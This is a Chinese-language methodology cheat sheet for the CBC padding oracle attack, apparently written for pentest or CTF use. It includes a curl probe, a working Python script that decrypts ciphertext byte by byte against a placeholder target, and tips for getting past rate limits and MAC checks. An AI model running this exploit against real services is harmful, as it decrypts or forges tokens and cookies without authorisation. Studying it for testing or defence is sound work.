# Padding Oracle

## 前提

- CBC 模式，服务端解密后校验 PKCS#7 填充
- 填充错误与其它错误有**可区分**的响应（状态码、文案、时延）
- 攻击者能提交任意密文（通常是 cookie、token、参数）

## 判定 oracle

```bash
# 同一密文改最后一字节，比较两种响应
curl -sS -o /dev/null -w '%{http_code} %{size_download}\n' 'https://TARGET/x?c=BASE64_CIPHERTEXT'
# 翻转倒数第二块最后一字节
```

填充正确 → 业务处理（可能报其他错）；填充错误 → 统一的 padding error。两者只要稳定不同，就够用。

## 逐字节解密

```python
import requests, base64

def oracle(ct: bytes) -> bool:
    r = requests.get("https://TARGET/x", params={"c": base64.b64encode(ct).decode()}, timeout=5)
    return "padding" not in r.text.lower()   # 换成实际的填充错误判据

def decrypt(ct: bytes, bs: int = 16) -> bytes:
    out = b""
    blocks = [ct[i:i+bs] for i in range(0, len(ct), bs)]
    for bi in range(1, len(blocks)):
        prev, cur = bytearray(blocks[bi-1]), blocks[bi]
        plain = bytearray(bs)
        for pad in range(1, bs + 1):
            for guess in range(256):
                mod = bytearray(prev)
                mod[-pad] = guess
                for j in range(1, pad):
                    mod[-j] = plain[-j] ^ pad
                if oracle(bytes(mod) + cur):
                    # 去掉 pad=1 时"改了倒数第二字节仍合法"的假阳性
                    if pad == 1 and guess == prev[-1]:
                        continue
                    plain[-pad] = guess ^ pad
                    break
        out += bytes(plain)
    return out
```

加密用同样的 oracle 反向构造即可（选择明文 → 调整前一块）。

## 判定

- 解出明文有结构（JSON、`flag{`、`user=`）才算成立
- 只解出乱码：oracle 判错（时延抖动、WAF 页），先校准基线与假阳性
- 假阳性典型：pad=1 时改倒数第二字节仍返回"填充正确"

## 失败分支

| 现象 | 下一步 |
| --- | --- |
| 两种错误不可区分 | 看时延、看响应长度、看 Set-Cookie 变化 |
| 有 MAC 校验 | 先找 MAC 与解密顺序；MAC-then-encrypt 才可能绕过 |
| 请求被限速 | 降到 1 rps，记录速率阈值；oracle 攻击是 O(256×n) 次请求 |
| 密文不可提交 | 找其他入口：cookie 解码、文件头、URL 参数 |
